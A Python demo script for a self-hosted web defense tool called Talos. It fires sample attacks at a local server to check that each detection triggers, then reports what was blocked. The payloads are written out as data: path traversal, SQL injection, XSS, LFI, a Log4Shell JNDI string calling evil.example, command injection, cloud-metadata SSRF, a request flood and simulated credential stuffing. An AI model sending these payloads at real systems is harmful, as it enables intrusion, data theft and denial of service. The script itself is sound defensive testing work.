"""Talos self-defense DEMO — trigger EVERY implemented detection on demand.

Start the server first:
    .\\venv\\Scripts\\python.exe run.py        # http://127.0.0.1:8000
Then, in another terminal:
    .\\venv\\Scripts\\python.exe scripts\\demo_attacks.py
    .\\venv\\Scripts\\python.exe scripts\\demo_attacks.py --reset   # unblock demo IPs afterwards

It fires path-traversal, sensitive-file, SQLi, XSS, LFI/RFI, Log4Shell, command
injection, SSRF, vuln-scan, attack-tool-UA, DDoS/flood, brute-force and
credential-stuffing attacks — each from a different fake attacker IP (spoofed via
X-Forwarded-For, because Talos never blocks loopback). Then it reads the live
defense status and prints what got detected + auto-blocked. Watch it live at /admin.

Fake source IPs use the RFC-5737 documentation range (203.0.113.0/24) — not real hosts.
"""
from __future__ import annotations
import argparse
import sys
import time

sys.path.insert(0, ".")
import httpx
from app.config import get_settings

S = get_settings()
BASE = f"http://{S.host}:{S.port}"
ADMIN = (S.admin_username, S.admin_password)

OK, BAD, ARROW = "✓", "✗", "→"

# (label, attacker_ip, method, path, query-params, extra-headers, expected defense type)
EXPLOITS = [
    ("Path traversal",        "203.0.113.10", "/",            {"file": "../../../../etc/passwd"},            {}, "path traversal"),
    ("Sensitive-file probe",  "203.0.113.11", "/.git/config", {},                                            {}, "sensitive-file probe"),
    ("SQL injection",         "203.0.113.12", "/",            {"id": "1' OR 1=1-- -"},                       {}, "SQL injection"),
    ("XSS attempt",           "203.0.113.13", "/",            {"q": "<script>alert(1)</script>"},            {}, "XSS attempt"),
    ("LFI / RFI",             "203.0.113.14", "/",            {"page": "php://filter/resource=index"},       {}, "LFI/RFI"),
    ("Log4Shell",             "203.0.113.15", "/",            {"x": "${jndi:ldap://evil.example/a}"},        {}, "Log4Shell (CVE-2021-44228)"),
    ("Command injection",     "203.0.113.16", "/",            {"cmd": ";whoami"},                            {}, "command injection"),
    ("SSRF / cloud-metadata", "203.0.113.17", "/",            {"url": "http://169.254.169.254/latest/meta-data/"}, {}, "SSRF / cloud-metadata"),
    ("Vuln-scan paths",       "203.0.113.18", "/wp-admin/",   {},                                            {}, "vuln scan"),
    ("Attack-tool UA",        "203.0.113.19", "/",            {},                          {"User-Agent": "sqlmap/1.7.2#stable"}, "attack tool"),
]
DDOS_IP, BRUTE_IP, STUFF_IP = "203.0.113.50", "203.0.113.51", "203.0.113.52"
DEMO_IPS = [e[1] for e in EXPLOITS] + [DDOS_IP, BRUTE_IP, STUFF_IP]


def line(label, ip, detail, ok=True):
    print(f"  [{OK if ok else BAD}] {label:<24} {ip:<14} {ARROW} {detail}")


def server_up(c) -> bool:
    try:
        c.get("/api/health", timeout=4)
        return True
    except Exception:
        return False


def fire_exploits(c):
    print("\n>> Exploitation signatures (one crafted request each):")
    for label, ip, path, params, headers, _exp in EXPLOITS:
        try:
            r = c.get(path, params=params, headers={"X-Forwarded-For": ip, **headers})
            detail = f"HTTP {r.status_code}" + (" — auto-blocked" if r.status_code == 403 else "")
            line(label, ip, detail, ok=(r.status_code == 403))
        except Exception as e:  # noqa: BLE001
            line(label, ip, f"error: {e}", ok=False)


def fire_ddos(c):
    print("\n>> DDoS / flooding (rapid requests from one IP):")
    n = S.defense_rate_max + 15
    blocked_at = None
    for i in range(n):
        try:
            r = c.get("/api/health", headers={"X-Forwarded-For": DDOS_IP})
            if r.status_code == 403 and blocked_at is None:
                blocked_at = i + 1
        except Exception:
            break
    line("DDoS / flooding", DDOS_IP,
         f"blocked at request #{blocked_at}" if blocked_at else f"sent {n} (threshold {S.defense_rate_max}/10s)",
         ok=bool(blocked_at))


def fire_logins(c):
    print("\n>> Login attacks (via /api/security/login-alert):")
    for i in range(S.defense_login_max_fails + 1):
        c.post("/api/security/login-alert", headers={"X-Forwarded-For": BRUTE_IP},
               json={"email": "victim@corp.com", "event": "attempt"})
    line("Brute force (login)", BRUTE_IP, f"{S.defense_login_max_fails}+ failed logins, same user")
    for i in range(S.defense_distinct_users + 1):
        c.post("/api/security/login-alert", headers={"X-Forwarded-For": STUFF_IP},
               json={"email": f"user{i}@corp.com", "event": "attempt"})
    line("Credential stuffing", STUFF_IP, f"{S.defense_distinct_users}+ different usernames")


def read_status():
    r = httpx.get(f"{BASE}/api/admin/defense", auth=ADMIN, timeout=10)
    r.raise_for_status()
    return r.json()


def report(st):
    by_type = st.get("attacks_by_type", {})
    expected = [e[5] for e in EXPLOITS] + ["DDoS / flooding", "brute force (login)", "credential stuffing"]
    print("\n" + "=" * 60)
    print("DETECTIONS REGISTERED BY TALOS SELF-DEFENSE")
    print("=" * 60)
    hit = 0
    for t in expected:
        got = by_type.get(t, 0)
        if got:
            hit += 1
        print(f"  [{OK if got else BAD}] {t:<28} x{got}")
    print("-" * 60)
    print(f"  Blocked IPs now: {st.get('blocked_count', 0)}")
    print(f"  Total attacks auto-blocked: {st.get('events_total', 0)}")
    print(f"\n  Recent events:")
    for ev in st.get("recent_events", [])[:14]:
        print(f"    {ev.get('ts','')}  {ev.get('ip',''):<14} {ev.get('type',''):<24} {ev.get('detail','')[:46]}")
    print("\n" + "=" * 60)
    print(f"  RESULT: {hit}/{len(expected)} detection types triggered "
          + (OK if hit == len(expected) else f"({len(expected)-hit} missing)"))
    print("  Watch it live in the admin dashboard:  " + BASE + "/admin")
    print("  Re-run with  --reset  to unblock the demo IPs.")
    print("=" * 60)


def reset():
    print("Unblocking demo IPs ...")
    for ip in DEMO_IPS:
        try:
            httpx.post(f"{BASE}/api/admin/defense/unblock", auth=ADMIN, json={"ip": ip}, timeout=8)
        except Exception:
            pass
    print(f"Cleared {len(DEMO_IPS)} demo IPs. Status now:")
    try:
        st = read_status()
        print(f"  Blocked IPs: {st.get('blocked_count', 0)}")
    except Exception as e:  # noqa: BLE001
        print(f"  (could not read status: {e})")


def main():
    ap = argparse.ArgumentParser(description="Talos self-defense demo")
    ap.add_argument("--reset", action="store_true", help="unblock the demo IPs and exit")
    args = ap.parse_args()

    print("=" * 60)
    print("  TALOS SELF-DEFENSE — LIVE ATTACK DEMO")
    print(f"  Target: {BASE}")
    print("=" * 60)

    with httpx.Client(base_url=BASE, timeout=8.0) as c:
        if not server_up(c):
            print(f"\n!! Server not reachable at {BASE}. Start it first:")
            print("   .\\venv\\Scripts\\python.exe run.py\n")
            sys.exit(1)

        if args.reset:
            reset()
            return

        try:
            pre = read_status()
            if not pre.get("enabled", True):
                print("\n!! DEFENSE_ENABLED is false in .env — detections won't fire. Enable it and retry.\n")
        except httpx.HTTPStatusError:
            print("\n!! Admin auth failed (check ADMIN_USERNAME / ADMIN_PASSWORD in .env). "
                  "Attacks will still fire; status read needs admin.\n")

        print(f"\nThresholds: >{S.defense_rate_max} req/10s · {S.defense_login_max_fails} failed logins · "
              f"{S.defense_distinct_users} usernames · block {S.defense_block_minutes} min")
        print("Each attack uses a different fake source IP (203.0.113.x) so every one is detected separately.")

        fire_exploits(c)
        fire_ddos(c)
        fire_logins(c)

    time.sleep(0.4)
    try:
        report(read_status())
    except Exception as e:  # noqa: BLE001
        print(f"\nCould not read /api/admin/defense ({e}).")
        print("The attacks DID fire — open the /admin dashboard to see the blocks.")


if __name__ == "__main__":
    main()
